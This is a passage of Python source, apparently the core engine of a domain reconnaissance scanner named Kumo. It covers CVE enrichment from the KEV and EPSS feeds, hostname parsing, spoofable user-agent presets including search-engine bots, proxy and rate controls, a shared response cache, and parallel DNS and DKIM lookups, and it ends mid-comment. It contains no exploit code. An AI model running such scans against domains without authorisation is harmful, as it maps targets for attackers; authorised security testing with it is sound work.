#!/usr/bin/env python3
"""
Kumo v1.0 — Core Recon Engine
All scanning modules, separated from CLI/Web presentation.
"""

import os
import socket
import ssl
import threading
import concurrent.futures
import re
import ipaddress
import json
from datetime import datetime
from urllib.parse import quote, urlsplit

try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False


# ═══════════════════════════════════════════════════════════════
# UTILITIES
# ═══════════════════════════════════════════════════════════════

# ═══════════════════════════════════════════════════════════════
# CVE ENRICHMENT: CISA KEV + FIRST EPSS
# ═══════════════════════════════════════════════════════════════
# CVSS says how bad a flaw is in theory. KEV says it is being exploited now;
# EPSS gives the probability of exploitation in the next 30 days. Both feeds
# are public and need no key. Every finding that carries a CVE gets both, and
# findings are ordered KEV first, then EPSS, then severity.

KEV_FEED_URL = "https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json"
EPSS_API_URL = "https://api.first.org/data/v1/epss"
_CVE_RE = re.compile(r'^CVE-\d{4}-\d{4,}$', re.I)
_KEV_MEM = {"t": 0, "data": None}
_EPSS_MEM = {}
_ENRICH_LOCK = threading.Lock()


def _kev_catalog():
    """{CVE: {date_added, ransomware, name}} from CISA, cached on disk for a day."""
    import time as _t
    with _ENRICH_LOCK:
        if _KEV_MEM["data"] is not None and _t.time() - _KEV_MEM["t"] < 3600:
            return _KEV_MEM["data"]
        cache = os.path.join(os.path.expanduser("~"), ".kumo", "cache", "kev.json")
        raw = None
        try:
            if os.path.exists(cache) and _t.time() - os.path.getmtime(cache) < 86400:
                with open(cache) as fh:
                    raw = json.load(fh)
        except Exception:
            raw = None
        if raw is None:
            r = req(KEV_FEED_URL, timeout=20)
            if r is not None:
                try:
                    raw = r.json()
                    os.makedirs(os.path.dirname(cache), exist_ok=True)
                    with open(cache, "w") as fh:
                        json.dump(raw, fh)
                except Exception:
                    raw = None
        data = {}
        for v in (raw or {}).get("vulnerabilities", []) or []:
            cid = (v.get("cveID") or "").upper()
            if cid:
                data[cid] = {"date_added": v.get("dateAdded"),
                             "ransomware": (v.get("knownRansomwareCampaignUse") or "").lower() == "known",
                             "name": v.get("vulnerabilityName")}
        _KEV_MEM.update({"t": _t.time(), "data": data if raw is not None else None})
        return data


def _epss_scores(cves):
    """{CVE: (score, percentile)} from FIRST, in batches of 100, memoised."""
    want = [c for c in {c.upper() for c in cves} if c not in _EPSS_MEM]
    for i in range(0, len(want), 100):
        batch = want[i:i + 100]
        r = req(f"{EPSS_API_URL}?cve={','.join(batch)}", timeout=15)
        got = {}
        if r is not None:
            try:
                for row in (r.json() or {}).get("data", []) or []:
                    got[row["cve"].upper()] = (float(row.get("epss", 0)), float(row.get("percentile", 0)))
            except Exception:
                pass
        for c in batch:
            _EPSS_MEM[c] = got.get(c)
    return {c.upper(): _EPSS_MEM.get(c.upper()) for c in cves}


def _collect_cves(obj, out):
    """Every CVE id in a module result: finding 'cve' fields and cve/vuln lists."""
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k in ("cve", "cve_id") and isinstance(v, str) and _CVE_RE.match(v):
                out.add(v.upper())
            elif k in ("cves", "vulns") and isinstance(v, list):
                for x in v:
                    if isinstance(x, str) and _CVE_RE.match(x):
                        out.add(x.upper())
            else:
                _collect_cves(v, out)
    elif isinstance(obj, list):
        for x in obj:
            _collect_cves(x, out)


_SEV_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}


def enrich_result(result):
    """
    Add KEV/EPSS intelligence to a module result in place, and return it.

    Findings with a CVE gain kev / kev_ransomware / epss / epss_percentile;
    the result gains cve_intel {CVE: {...}} covering CVE lists too (Shodan).
    A finding on KEV is raised to at least "high".
    """
    if not isinstance(result, dict) or os.environ.get("KUMO_NO_ENRICH"):
        return result
    cves = set()
    _collect_cves(result, cves)
    if not cves:
        return result
    try:
        kev = _kev_catalog() or {}
    except Exception:
        kev = {}
    try:
        epss = _epss_scores(cves)
    except Exception:
        epss = {}
    intel = {}
    for c in sorted(cves):
        e = epss.get(c)
        intel[c] = {"kev": c in kev, "kev_ransomware": bool(kev.get(c, {}).get("ransomware")),
                    "kev_added": kev.get(c, {}).get("date_added"),
                    "epss": round(e[0], 5) if e else None,
                    "epss_percentile": round(e[1], 4) if e else None}
    result["cve_intel"] = intel

    def _walk(obj):
        if isinstance(obj, dict):
            c = obj.get("cve")
            if isinstance(c, str) and c.upper() in intel and ("severity" in obj or "name" in obj):
                i = intel[c.upper()]
                obj.update({"kev": i["kev"], "kev_ransomware": i["kev_ransomware"],
                            "epss": i["epss"], "epss_percentile": i["epss_percentile"]})
                if i["kev"] and _SEV_ORDER.get(obj.get("severity", "info"), 9) > 1:
                    obj["severity"] = "high"
            for v in obj.values():
                _walk(v)
        elif isinstance(obj, list):
            for v in obj:
                _walk(v)
    _walk(result)
    if isinstance(result.get("findings"), list):
        if isinstance(result.get("severity_counts"), dict):
            cnt = {}
            for f in result["findings"]:
                cnt[f.get("severity", "info")] = cnt.get(f.get("severity", "info"), 0) + 1
            result["severity_counts"] = cnt
        result["findings"].sort(key=lambda f: (not f.get("kev"), -(f.get("epss") or 0),
                                               _SEV_ORDER.get(f.get("severity", "info"), 9)))
    return result


def clean_domain(d):
    """
    Turn what a user typed into a bare hostname, or None.
    Accepts URLs, ports, paths, queries, user@, a trailing dot, upper case and
    unicode names (sent as punycode). Every label: 1-63 letters, digits or
    hyphens, not starting or ending with a hyphen. The TLD is letters (or xn--).
    """
    if not isinstance(d, str):
        return None
    d = d.strip().lower()
    d = re.sub(r'^[a-z][a-z0-9+.\-]*://', '', d)
    d = re.split(r'[/?#\\]', d, 1)[0]
    d = d.rsplit('@', 1)[-1]
    d = d.split(':')[0].strip().rstrip('.')
    if not d:
        return None
    if not d.isascii():
        try:
            d = d.encode('idna').decode('ascii')
        except Exception:
            return None
    if len(d) > 253:
        return None
    label = r'(?!-)[a-z0-9\-]{1,63}(?<!-)'
    if not re.fullmatch(rf'(?:{label}\.)+(?:[a-z]{{2,63}}|xn--[a-z0-9\-]{{1,59}})', d):
        return None
    return d


def req(url, timeout=10, headers=None):
    if not HAS_REQUESTS:
        return None
    h = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36", "Accept": "*/*"}
    if headers:
        h.update(headers)
    try:
        r = requests.get(url, headers=h, timeout=timeout, verify=True, allow_redirects=True)
        return r if r.status_code == 200 else None
    except Exception:
        return None


DEFAULT_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"

UA_PRESETS = {
    "chrome": DEFAULT_UA,
    "firefox": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "edge": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0",
    "safari": "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "chrome-linux": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "android": "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36",
    "iphone": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "googlebot": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "bingbot": "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "curl": "curl/8.7.1",
}

_BROWSER_PRESETS = ("chrome", "firefox", "edge", "safari", "chrome-linux", "android", "iphone")
_HEADER_NAME_RE = re.compile(r"^[!#$%&'*+.^_`|~0-9A-Za-z-]+$")
_HTTP_PROFILES = {}
_HTTP_PROFILES_LOCK = threading.Lock()


def resolve_user_agent(value):
    if not value:
        return None
    value = str(value).strip()
    if not value:
        return None
    if "\r" in value or "\n" in value or "\x00" in value:
        # a raw socket probe writes this straight into a request line
        raise ValueError("Invalid User-Agent (control characters)")
    key = value.lower()
    if key == "random":
        return "random"
    return UA_PRESETS.get(key, value)


def parse_headers(raw):
    if not raw:
        return {}
    if isinstance(raw, dict):
        items = list(raw.items())
    else:
        if isinstance(raw, str):
            raw = raw.splitlines()
        items = []
        for line in raw:
            line = str(line).strip()
            if not line:
                continue
            if ":" not in line:
                raise ValueError(f"Invalid header (expected 'Name: value'): {line}")
            name, value = line.split(":", 1)
            items.append((name, value))
    headers = {}
    for name, value in items:
        name = str(name).strip()
        value = "" if value is None else str(value).strip()
        if not _HEADER_NAME_RE.match(name):
            raise ValueError(f"Invalid header name: {name!r}")
        if "\r" in value or "\n" in value:
            raise ValueError(f"Invalid header value for {name}")
        headers[name] = value
    return headers


def set_http_profile(domain, user_agent=None, headers=None):
    headers = parse_headers(headers)
    for name in list(headers):
        if name.lower() == "user-agent":
            user_agent = user_agent or headers.pop(name)
    profile = {"user_agent": resolve_user_agent(user_agent), "headers": headers}
    if not profile["user_agent"] and not profile["headers"]:
        return None
    token = object()
    with _HTTP_PROFILES_LOCK:
        _HTTP_PROFILES.setdefault(domain.lower(), []).append((token, profile))
    return token


def clear_http_profile(domain, token):
    if token is None:
        return
    key = domain.lower()
    with _HTTP_PROFILES_LOCK:
        stack = [entry for entry in _HTTP_PROFILES.get(key, []) if entry[0] is not token]
        if stack:
            _HTTP_PROFILES[key] = stack
        else:
            _HTTP_PROFILES.pop(key, None)


# ── Network options for traffic to the target: proxy, rate limit, timeout ──
# Applied only to requests whose host is in scope (the target and its
# subdomains), so a Burp proxy sees the scan and third-party APIs (crt.sh,
# Shodan, KEV) are neither slowed down nor routed through it.
# Options are kept per target, so two scans running at the same time (two
# dashboard tabs) never share a proxy, a rate or a timeout.
_NET = {"scope": set(), "proxy": None, "rate": None, "timeout": None, "last": 0.0, "targets": {}}
_NET_LOCK = threading.Lock()

SCOPE_EXCLUDE = set()


def _excluded(host):
    """True if host (or a parent of it) is on the out-of-scope list."""
    h = (host or "").lower().rstrip(".")
    return any(h == x or h.endswith("." + x) for x in SCOPE_EXCLUDE)


def _positive(v):
    """A finite number above 0, or None."""
    try:
        f = float(v)
    except (TypeError, ValueError):
        return None
    return f if (f == f and f not in (float("inf"),) and f > 0) else None


def set_network_options(domain, proxy=None, rate=None, timeout=None):
    """Register a scan target and its network options. Returns an undo token."""
    import itertools as _it
    d = (domain or "").lower().rstrip(".")
    with _NET_LOCK:
        t = _NET["targets"].setdefault(d, {"refs": 0, "stack": [], "last": 0.0})
        t["refs"] += 1
        tok = (d, next(_NET_SEQ))
        t["stack"].append((tok, {"proxy": proxy or None, "rate": _positive(rate), "timeout": _positive(timeout)}))
        _NET["scope"].add(d)
        _net_mirror()
    return tok


_NET_SEQ = __import__("itertools").count(1)


def _net_mirror():
    """Keep the old flat keys showing the newest options (read by older code and tests)."""
    cur = {"proxy": None, "rate": None, "timeout": None}
    for t in _NET["targets"].values():
        if t["stack"]:
            cur = t["stack"][-1][1]
    _NET.update({"proxy": cur["proxy"], "rate": cur["rate"], "timeout": cur["timeout"]})


def clear_network_options(token):
    with _NET_LOCK:
        d = token[0] if isinstance(token, tuple) else (token or "").lower()
        t = _NET["targets"].get(d)
        if t:
            t["stack"] = [x for x in t["stack"] if x[0] != token] if isinstance(token, tuple) else t["stack"][:-1]
            t["refs"] -= 1
            if t["refs"] <= 0:
                _NET["targets"].pop(d, None)
                _NET["scope"].discard(d)
        _net_mirror()


def _net_target(host):
    """The most specific registered target that covers host."""
    host = (host or "").lower().rstrip(".")
    best = None
    for d in _NET["targets"]:
        if (host == d or host.endswith("." + d)) and (best is None or len(d) > len(best)):
            best = d
    return best


def _in_scope(host):
    return _net_target(host) is not None


def _apply_network_options(url, kwargs):
    import time as _t
    try:
        host = urlsplit(str(url)).hostname
    except ValueError:
        return
    hh = next((str(v).split(":")[0] for k, v in (kwargs.get("headers") or {}).items()
               if str(k).lower() == "host"), None)
    with _NET_LOCK:
        d = _net_target(host) or (hh and _net_target(hh))
        t = _NET["targets"].get(d) if d else None
        if not t or not t["stack"]:
            return
        opts = t["stack"][-1][1]
        wait = 0.0
        if opts["rate"]:
            gap = 1.0 / opts["rate"]
            now = _t.time()
            wait = t["last"] + gap - now
            t["last"] = max(now, t["last"] + gap)
    if opts["proxy"]:
        kwargs["proxies"] = {"http": opts["proxy"], "https": opts["proxy"]}
        kwargs["verify"] = False          # an intercepting proxy re-signs TLS
    if opts["timeout"]:
        kwargs["timeout"] = opts["timeout"]
    if wait > 0:
        _t.sleep(wait)


def http_profile(host):
    if not host or not _HTTP_PROFILES:
        return None
    host = host.lower().rstrip(".")
    with _HTTP_PROFILES_LOCK:
        for domain, stack in _HTTP_PROFILES.items():
            if stack and (host == domain or host.endswith("." + domain)):
                return stack[-1][1]
    return None


def profile_user_agent(host, default=DEFAULT_UA):
    profile = http_profile(host)
    ua = profile and profile["user_agent"]
    if ua == "random":
        import random
        return UA_PRESETS[random.choice(_BROWSER_PRESETS)]
    return ua or default


def profile_headers(host):
    profile = http_profile(host)
    return dict(profile["headers"]) if profile else {}


def _merge_profile_headers(host, headers):
    from requests.structures import CaseInsensitiveDict
    merged = CaseInsensitiveDict(profile_headers(host))
    if headers:
        merged.update(headers)
    ua = profile_user_agent(host, default=None)
    if ua:
        merged["User-Agent"] = ua
    return merged


# ── Per-scan HTTP response cache ─────────────────────────────────────
# Modules run in parallel and many of them start by fetching the same pages:
# the homepage alone was fetched by more than ten modules per scan. While a
# scan is running, GET and HEAD answers from the target (and its subdomains)
# are kept for the rest of that scan, and requests that arrive while the same
# request is already in flight wait for it instead of going out again.
#
# Only safe requests are shared: no body, not streamed. The key is method,
# URL, params, redirect handling and the headers that change the answer. A
# browser User-Agent and the Accept* headers are left out, so modules that use
# different browser strings still share the homepage; a bot or tool UA, a
# Cookie, a Host header or any custom header keeps its own entry. A module
# that must see a fresh answer sends "X-Kumo-Fresh: 1" (stripped before
# sending). _raw_get() bypasses the cache on purpose.
_HCACHE = {}
_HCACHE_LOCK = threading.Lock()
_HCACHE_MAX = 6000
_HCACHE_MAX_BODY = 8 * 1024 * 1024
_HCACHE_SKIP_HEADERS = {"accept", "accept-encoding", "accept-language", "connection",
                        "cache-control", "pragma", "upgrade-insecure-requests"}
_BROWSER_UA_RE = re.compile(r"^Mozilla/5\.0 \((?:Windows|Macintosh|X11|Linux|iPhone|iPad)", re.I)


def http_cache_begin(domain):
    """Start sharing responses for a scan of `domain`. Returns the token for http_cache_end."""
    d = (domain or "").lower()
    with _HCACHE_LOCK:
        entry = _HCACHE.get(d)
        if entry:
            entry["refs"] += 1
        else:
            _HCACHE[d] = {"refs": 1, "store": {}, "inflight": {}, "hits": 0, "misses": 0, "shared": 0}
    return d


def http_cache_end(token):
    with _HCACHE_LOCK:
        entry = _HCACHE.get(token)
        if entry:
            entry["refs"] -= 1
            if entry["refs"] <= 0:
                _HCACHE.pop(token, None)


def http_cache_stats(domain):
    """{hits, misses, shared, entries} for a running scan, or None."""
    with _HCACHE_LOCK:
        e = _HCACHE.get((domain or "").lower())
        return None if not e else {"hits": e["hits"], "misses": e["misses"],
                                   "shared": e["shared"], "entries": len(e["store"])}


def _hcache_scope(host):
    host = (host or "").lower().rstrip(".")
    for d in list(_HCACHE):
        dh = d.split(":")[0]
        if host == dh or host.endswith("." + dh):
            return _HCACHE.get(d)
    return None


def _hcache_key(method, url, kwargs):
    hk = []
    for k, v in (kwargs.get("headers") or {}).items():
        kl = str(k).lower()
        if kl in _HCACHE_SKIP_HEADERS:
            continue
        if kl == "user-agent" and _BROWSER_UA_RE.match(str(v or "")) and "bot" not in str(v).lower():
            continue
        hk.append((kl, str(v)))
    params = kwargs.get("params")
    try:
        params = tuple(sorted(params.items())) if isinstance(params, dict) else repr(params)
    except Exception:
        params = repr(params)
    return (method, str(url), params, bool(kwargs.get("allow_redirects", True)),
            tuple(sorted(hk)), repr(kwargs.get("cookies")))


def _hcache_copy(resp):
    import copy as _copy
    try:
        return _copy.copy(resp)
    except Exception:
        return resp


# ── Results one module hands to another in the same scan ─────────────
# The control panel module reuses the port scan instead of connecting to the
# same ports again. The runner announces what will be published (expect), the
# producer publishes it (put), the consumer waits for it only if it was
# announced (get). Nothing announced means "run it yourself".
_SHARED = {}
_SHARED_LOCK = threading.Lock()


def shared_expect(key, domain):
    """Announce that a value will be put. A slot still waiting (another scan of
    the same domain is running) is shared instead of replaced, so its waiters
    are never orphaned."""
    with _SHARED_LOCK:
        k = (key, (domain or "").lower())
        cur = _SHARED.get(k)
        if cur and not cur["event"].is_set():
            return
        _SHARED[k] = {"event": threading.Event(), "value": None}


def shared_put(key, domain, value):
    with _SHARED_LOCK:
        e = _SHARED.get((key, (domain or "").lower()))
    if e:
        e["value"] = value
        e["event"].set()


def shared_get(key, domain, timeout=600):
    with _SHARED_LOCK:
        e = _SHARED.get((key, (domain or "").lower()))
    if not e:
        return None
    e["event"].wait(timeout)
    return e["value"]


def shared_reset(domain):
    """Drop finished slots of a domain. Slots still waiting belong to a running scan and stay."""
    d = (domain or "").lower()
    with _SHARED_LOCK:
        for k in [k for k in _SHARED if k[1] == d and _SHARED[k]["event"].is_set()]:
            _SHARED.pop(k, None)



if HAS_REQUESTS:
    _orig_session_request = requests.sessions.Session.request

    def _profile_target(url, headers):
        try:
            host = urlsplit(str(url)).hostname
        except ValueError:
            host = None
        if http_profile(host):
            return host
        for name, value in (headers or {}).items():
            if str(name).lower() == "host" and value:
                host = str(value).split(":")[0]
                return host if http_profile(host) else None
        return None

    def _send(self, method, url, kwargs):
        if _NET["scope"]:
            _apply_network_options(url, kwargs)
        return _orig_session_request(self, method, url, **kwargs)

    def _profiled_session_request(self, method, url, **kwargs):
        if _HTTP_PROFILES:
            target = _profile_target(url, kwargs.get("headers"))
            if target:
                kwargs["headers"] = _merge_profile_headers(target, kwargs.get("headers"))
        hdrs = kwargs.get("headers") or {}
        fresh = [k for k in hdrs if str(k).lower() == "x-kumo-fresh"]
        if fresh:
            hdrs = {k: v for k, v in hdrs.items() if str(k).lower() != "x-kumo-fresh"}
            kwargs["headers"] = hdrs
        m = str(method).upper()
        if (not _HCACHE or fresh or m not in ("GET", "HEAD") or kwargs.get("stream")
                or kwargs.get("data") or kwargs.get("json") or kwargs.get("files")):
            return _send(self, method, url, kwargs)
        try:
            host = urlsplit(str(url)).hostname
        except ValueError:
            host = None
        scope = _hcache_scope(host)
        if scope is None:
            return _send(self, method, url, kwargs)
        key = _hcache_key(m, url, kwargs)
        with _HCACHE_LOCK:
            hit = scope["store"].get(key)
            if hit is not None:
                scope["hits"] += 1
                return _hcache_copy(hit)
            ev = scope["inflight"].get(key)
            leader = ev is None
            if leader:
                ev = threading.Event()
                scope["inflight"][key] = ev
        if not leader:
            ev.wait(60)
            with _HCACHE_LOCK:
                hit = scope["store"].get(key)
                if hit is not None:
                    scope["shared"] += 1
                    return _hcache_copy(hit)
            return _send(self, method, url, kwargs)       # the first one failed: go ourselves
        try:
            resp = _send(self, method, url, kwargs)
            try:
                size = len(resp.content or b"")
            except Exception:
                size = _HCACHE_MAX_BODY + 1
            with _HCACHE_LOCK:
                scope["misses"] += 1
                if size <= _HCACHE_MAX_BODY and len(scope["store"]) < _HCACHE_MAX:
                    scope["store"][key] = resp
            return _hcache_copy(resp)
        finally:
            with _HCACHE_LOCK:
                scope["inflight"].pop(key, None)
            ev.set()

    requests.sessions.Session.request = _profiled_session_request


def dns_query(domain, qtype):
    answers, _ = dns_query_ex(domain, qtype)
    return answers


def dns_query_ex(domain, qtype):
    """
    DNS over HTTPS, reporting whether the lookup itself succeeded.

    Returns (answers, status) where status is:
      "ok"       the resolver answered; [] then means the record does not exist
      "nxdomain" the name does not exist
      "error"    the lookup FAILED — absence proves nothing

    The distinction matters: scan_dns used to treat a failed lookup and a
    genuinely missing record identically, so a DoH hiccup was reported as
    "DMARC missing — spoofing risk" on a domain that publishes DMARC.
    """
    r = req(f"https://cloudflare-dns.com/dns-query?name={domain}&type={qtype}",
            headers={"Accept": "application/dns-json"})
    if not r:
        return [], "error"
    try:
        j = r.json()
    except Exception:
        return [], "error"
    rcode = j.get("Status", -1)
    if rcode == 0:
        return j.get("Answer", []) or [], "ok"
    if rcode == 3:
        return [], "nxdomain"
    return [], "error"


def _txt_values(answers):
    """
    TXT record strings from a DoH answer set.

    A long TXT record arrives as several quoted chunks that must be joined with
    no separator (RFC 7208 §3.3); splitting on the quotes and concatenating is
    what a resolver does, and getting it wrong corrupts long SPF and DKIM
    records.
    """
    out = []
    for a in answers:
        if a.get("type") != 16:
            continue
        data = (a.get("data") or "").strip()
        if '"' in data:
            parts = re.findall(r'"((?:[^"\\]|\\.)*)"', data)
            joined = "".join(p.replace('\\"', '"') for p in parts)
            out.append(joined if joined else data.strip('"'))
        else:
            out.append(data)
    return [t for t in out if t]


# Multi-label public suffixes, so the organisational domain of
# "mail.example.co.uk" is "example.co.uk" and not "co.uk". This is a pragmatic
# subset of the Public Suffix List covering the registry suffixes seen in
# practice; an unlisted one simply means the walk stops one level early, which
# costs a lookup rather than producing a wrong answer.
_MULTI_SUFFIX = {
    "co.uk", "org.uk", "me.uk", "ltd.uk", "plc.uk", "net.uk", "sch.uk",
    "ac.uk", "gov.uk", "nhs.uk", "police.uk", "mod.uk",
    "com.au", "net.au", "org.au", "edu.au", "gov.au", "asn.au", "id.au",
    "co.nz", "net.nz", "org.nz", "govt.nz", "ac.nz", "school.nz",
    "co.za", "org.za", "net.za", "web.za", "gov.za", "ac.za",
    "com.br", "net.br", "org.br", "gov.br", "edu.br",
    "com.mx", "org.mx", "gob.mx", "com.ar", "gob.ar", "org.ar",
    "co.jp", "or.jp", "ne.jp", "ac.jp", "go.jp", "ad.jp",
    "co.kr", "or.kr", "go.kr", "re.kr", "ac.kr",
    "com.cn", "net.cn", "org.cn", "gov.cn", "edu.cn", "ac.cn",
    "com.hk", "org.hk", "net.hk", "gov.hk", "edu.hk",
    "com.sg", "net.sg", "org.sg", "gov.sg", "edu.sg",
    "com.tr", "org.tr", "net.tr", "gov.tr", "edu.tr",
    "com.tn", "ens.tn", "fin.tn", "gov.tn", "ind.tn", "intl.tn",
    "nat.tn", "net.tn", "org.tn", "info.tn", "perso.tn", "tourism.tn",
    "com.eg", "org.eg", "net.eg", "gov.eg", "edu.eg",
    "com.sa", "net.sa", "org.sa", "gov.sa", "edu.sa",
    "co.ma", "net.ma", "org.ma", "gov.ma", "ac.ma",
    "com.ng", "org.ng", "net.ng", "gov.ng", "edu.ng",
    "co.ke", "or.ke", "ne.ke", "go.ke", "ac.ke",
    "com.ua", "net.ua", "org.ua", "gov.ua", "in.ua",
    "com.pl", "net.pl", "org.pl", "gov.pl", "edu.pl",
    "co.in", "net.in", "org.in", "gov.in", "ac.in", "edu.in", "firm.in",
    "com.pk", "net.pk", "org.pk", "gov.pk", "edu.pk",
    "com.my", "net.my", "org.my", "gov.my", "edu.my",
    "com.ph", "net.ph", "org.ph", "gov.ph", "edu.ph",
    "com.vn", "net.vn", "org.vn", "gov.vn", "edu.vn",
    "com.co", "net.co", "org.co", "com.pe", "com.ve", "com.ec",
    "com.uy", "com.py", "com.bo", "com.do", "com.gt", "com.pa",
    "co.il", "org.il", "net.il", "gov.il", "ac.il",
    "com.cy", "com.mt", "com.gr", "com.pt", "com.es", "com.it",
    "co.id", "or.id", "ac.id", "go.id", "web.id",
    "co.th", "in.th", "ac.th", "go.th", "or.th",
    "com.ru", "net.ru", "org.ru", "com.kw", "com.qa", "com.bh",
    "com.om", "com.jo", "com.lb", "com.ly", "com.dz",
}


def _parent_domains(domain):
    """
    Progressively shorter parent domains of a hostname, nearest first.

    Used for the DMARC organisational-domain fallback: a receiver that finds no
    record at the exact name queries the organisational domain (RFC 7489
    §6.6.3), so a scan of www.example.com must still see the policy published at
    example.com. The walk stops before a public suffix, so _dmarc.co.uk is never
    queried and a registry suffix can never be mistaken for a domain.
    """
    host = (domain or "").strip(".").lower()
    try:
        import ipaddress
        ipaddress.ip_address(host)
        return []            # an IP address has no parent domain to inherit from
    except Exception:
        pass
    labels = host.split(".")
    out = []
    # a hostname needs at least two labels to be a domain at all
    for i in range(1, max(0, len(labels) - 1)):
        cand = ".".join(labels[i:])
        if len(cand.split(".")) < 2:
            break
        if cand in _MULTI_SUFFIX:
            break            # the remainder is a registry suffix, not a domain
        out.append(cand)
        # stop once we have reached the organisational domain itself
        rest = ".".join(labels[i + 1:])
        if len(rest.split(".")) < 2 or rest in _MULTI_SUFFIX:
            break
    return out


def _parse_tags(record):
    """
    Parse a tag-value record ('v=DMARC1; p=reject; sp=none') into a dict.

    Substring matching on these records is a false-positive generator: 'p=none'
    is a substring of 'sp=none', so a domain publishing 'p=reject; sp=none' was
    reported as not enforcing. Tags are parsed, not searched.
    """
    tags = {}
    for part in (record or "").split(";"):
        part = part.strip()
        if not part or "=" not in part:
            continue
        k, _, v = part.partition("=")
        k = k.strip().lower()
        if k and k not in tags:          # first occurrence wins, per RFC
            tags[k] = v.strip()
    return tags


def resolve(domain):
    ips = {"v4": [], "v6": []}
    try:
        for r in socket.getaddrinfo(domain, None):
            a = r[4][0]
            try:
                o = ipaddress.ip_address(a)
                bucket = "v4" if o.version == 4 else "v6"
                if a not in ips[bucket]:
                    ips[bucket].append(a)
            except ValueError:
                pass
    except socket.gaierror:
        pass
    return ips


# ═══════════════════════════════════════════════════════════════
# MODULE: DNS
# ═══════════════════════════════════════════════════════════════

# ═══════════════════════════════════════════════════════════════
# DKIM SELECTORS
# ═══════════════════════════════════════════════════════════════
# DKIM keys live at <selector>._domainkey.<domain>, and a selector cannot be
# enumerated — it is only found by guessing the name. So "DKIM not found" really
# means "none of the selectors we tried existed", and reporting that as a
# weakness on a domain that signs its mail under a selector we never asked for
# is a false positive. The old list had nine entries, which missed most hosted
# mail providers.
#
# These are the published defaults of the common senders. Each one is one extra
# DoH query, all fired in parallel.
DKIM_SELECTORS = [
    # generic / self-hosted defaults
    "default", "dkim", "mail", "email", "smtp", "selector", "key1", "key2",
    "s1", "s2", "s3", "k1", "k2", "k3", "dkim1", "dkim2",
    "selector1", "selector2", "selector3", "mx", "mailer",
    # Google Workspace
    "google", "google1", "googleapps",
    # Microsoft 365 uses selector1/selector2 (above)
    # Zoho
    "zoho", "zmail", "zohomail",
    # SendGrid / Twilio
    "sendgrid", "smtpapi",
    # Mailchimp / Mandrill
    "mandrill", "mailchimp", "mc1", "mc2",
    # Postmark
    "pm", "postmark",
    # Mailgun
    "mailo", "mg",
    # SparkPost
    "sparkpost", "scph",
    # Fastmail
    "fm1", "fm2", "fm3",
    # Proton Mail
    "protonmail", "protonmail1", "protonmail2", "protonmail3",
    # HubSpot
    "hs1", "hs2",
    # Constant Contact / Campaign Monitor / Klaviyo
    "ctct1", "ctct2", "cm", "kl", "kl2",
    # Amazon SES (token selectors cannot be guessed; these are the aliases)
    "amazonses", "ses",
    # security gateways
    "mimecast", "pps", "ppsdkim", "barracuda", "sophos",
    # other platforms
    "mailjet", "sib", "brevo", "omnisend", "moosend", "benchmark",
    "elasticemail", "pepipost", "netcore", "turbo-smtp", "mxvault",
    "everlytickey1", "everlytickey2", "zendesk1", "zendesk2",
    "freshdesk", "intercom", "braze", "drip", "ac", "ml",
    "shopify", "squarespace", "wix", "godaddy", "dreamhost",
    "yandex", "mailru", "qq",
]


def scan_dns(domain):
    """
    Fully parallelized DNS scan.
    All record types, DMARC, and all DKIM selectors fire simultaneously.
    Typical time: ~0.4s instead of 3-5s.
    """
    results = {"ips": {}, "records": {}, "email_security": {}}
    TYPE_MAP = {"MX": 15, "NS": 2, "TXT": 16, "SOA": 6, "CNAME": 5, "CAA": 257}

    # Build all tasks to run in parallel:
    # - IP resolve
    # - 6 DNS record types
    # - DMARC TXT
    # - 9 DKIM selector TXT queries
    # Total: 17 parallel requests, all fire at once

    def fetch_record(args):
        qname, qtype, label = args
        answers, st = dns_query_ex(qname, qtype)
        return label, answers, st

    tasks = []
    # DNS record types
    for qtype in TYPE_MAP:
        tasks.append((domain, qtype, f"rec_{qtype}"))
    # DMARC
    tasks.append((f"_dmarc.{domain}", "TXT", "dmarc"))
    # Transport security: MTA-STS and SMTP TLS reporting
    tasks.append((f"_mta-sts.{domain}", "TXT", "mta_sts"))
    tasks.append((f"_smtp._tls.{domain}", "TXT", "tls_rpt"))
    # BIMI
    tasks.append((f"default._bimi.{domain}", "TXT", "bimi"))
    # DKIM selectors — all at once
    for sel in DKIM_SELECTORS:
        tasks.append((f"{sel}._domainkey.{domain}", "TXT", f"dkim_{sel}"))

    # Fire everything in parallel + resolve IPs simultaneously
    raw, status = {}, {}
    with concurrent.futures.ThreadPoolExecutor(max_workers=32) as ex:
        ip_future = ex.submit(resolve, domain)
        dns_futures = {ex.submit(fetch_record, t): t for t in tasks}

        results["ips"] = ip_future.result()
        for future in concurrent.futures.as_completed(dns_futures):
            label, answers, st = future.result()
            raw[label] = answers
            status[label] = st

    # Parse DNS records
    for qtype, expected in TYPE_MAP.items():
        answers = raw.get(f"rec_{qtype}", [])
        filtered = [a.get("data", "").strip('"').rstrip(".")
                    for a in answers if a.get("type") == expected]
        if filtered:
            results["records"][qtype] = filtered

    # ── SPF ───────────────────────────────────────────────────────────────
    # Mechanisms are tokenised rather than searched, so "+all" cannot be matched
